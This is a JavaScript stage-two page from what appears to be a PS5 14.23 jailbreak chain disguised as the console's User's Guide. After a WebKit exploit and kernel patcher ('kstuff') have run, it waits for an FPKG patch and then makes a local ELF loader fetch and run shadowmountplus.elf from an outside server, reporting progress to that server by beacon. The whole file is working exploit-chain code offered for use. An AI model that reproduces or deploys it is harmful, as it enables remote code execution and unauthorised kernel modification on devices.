/*
 * Guide page, stage 2 (loaded when the session cookie s2 is present).
 *
 * The WebKit chain already ran in this boot and elfldr is listening on
 * 127.0.0.1:9021. The page waits until kstuff has had time to install the
 * FPKG patch (about 1-2 minutes after the chain finished) and then navigates
 * to the local loader URL for ShadowMountPlus.
 */
(function () {
  'use strict';

  var P = {
    shadowmount: 'http://150.40.96.96/payloads/shadowmountplus.elf',
    smpWaitMs: 100000, // ~95 s after kstuff was requested (kstuff requested 5 s after chain)
  };

  function cookie(name) {
    var m = document.cookie.match(new RegExp('(?:^|;\\s*)' + name + '=([^;]*)'));
    return m ? decodeURIComponent(m[1]) : '';
  }
  function setCookie(name, value) {
    document.cookie = name + '=' + encodeURIComponent(String(value)) + '; path=/';
  }
  function status(text) {
    try {
      var el = document.getElementById('status');
      if (el) el.textContent = text;
    } catch (e) {}
  }
  function beacon(url) {
    try {
      navigator.sendBeacon(url, '1');
    } catch (e) {}
  }
  function loaderUrl(u) {
    return (
      'http://127.0.0.1:9021/?uri=' +
      encodeURIComponent(u + (u.indexOf('?') < 0 ? '?pipe=0' : '&pipe=0')) +
      '&x=1'
    );
  }

  var s2 = Number(cookie('s2') || 0);
  var s2s = Number(cookie('s2s') || 0);
  var now = Date.now();

  if (!s2 || now - s2 > 1800000) {
    document.cookie = 's2=; path=/; max-age=0';
    document.cookie = 's2s=; path=/; max-age=0';
    beacon('/beacon/AUTO_STAGE?e=0');
    status('PS5 14.23\n\nNo active session. Opening User\'s Guide again will run the chain.');
    return;
  }

  if (s2s) {
    beacon('/beacon/AUTO_STAGE?e=s2s&age=' + Math.round((now - s2) / 1000));
    status(
      'PS5 14.23 — payloads loaded\n\n' +
        'kstuff and ShadowMountPlus were requested in this boot.\n' +
        'ShadowMountPlus web UI: http://<console-ip>:10101\n' +
        'ftpsrv (if loaded): port 2121\n\n' +
        'More payloads: http://150.40.96.96/control.html\n' +
        'Reboot the console to run the chain again.',
    );
    return;
  }

  var age = Math.round((now - s2) / 1000);
  beacon('/beacon/AUTO_STAGE?e=s2&age=' + age);

  var wait = s2 + P.smpWaitMs - now;
  if (wait < 4000) wait = 4000;
  var secs = Math.ceil(wait / 1000);

  function paint() {
    status(
      'PS5 14.23 — chain complete (kstuff requested ' + age + ' s ago)\n\n' +
        'Wait for the PS5 notification "FPKG patch installed successfully"\n' +
        '(kstuff needs about 1–2 minutes).\n\n' +
        'Requesting ShadowMountPlus in ' + secs + ' s...\n' +
        'Keep this page open.',
    );
  }
  paint();

  var timer = setInterval(function () {
    secs--;
    if (secs <= 0) {
      clearInterval(timer);
      setCookie('s2s', String(Date.now()));
      beacon('/beacon/AUTO_NAV_SMP');
      status('PS5 14.23 — requesting ShadowMountPlus...');
      location.href = loaderUrl(P.shadowmount);
    } else {
      paint();
    }
  }, 1000);
})();
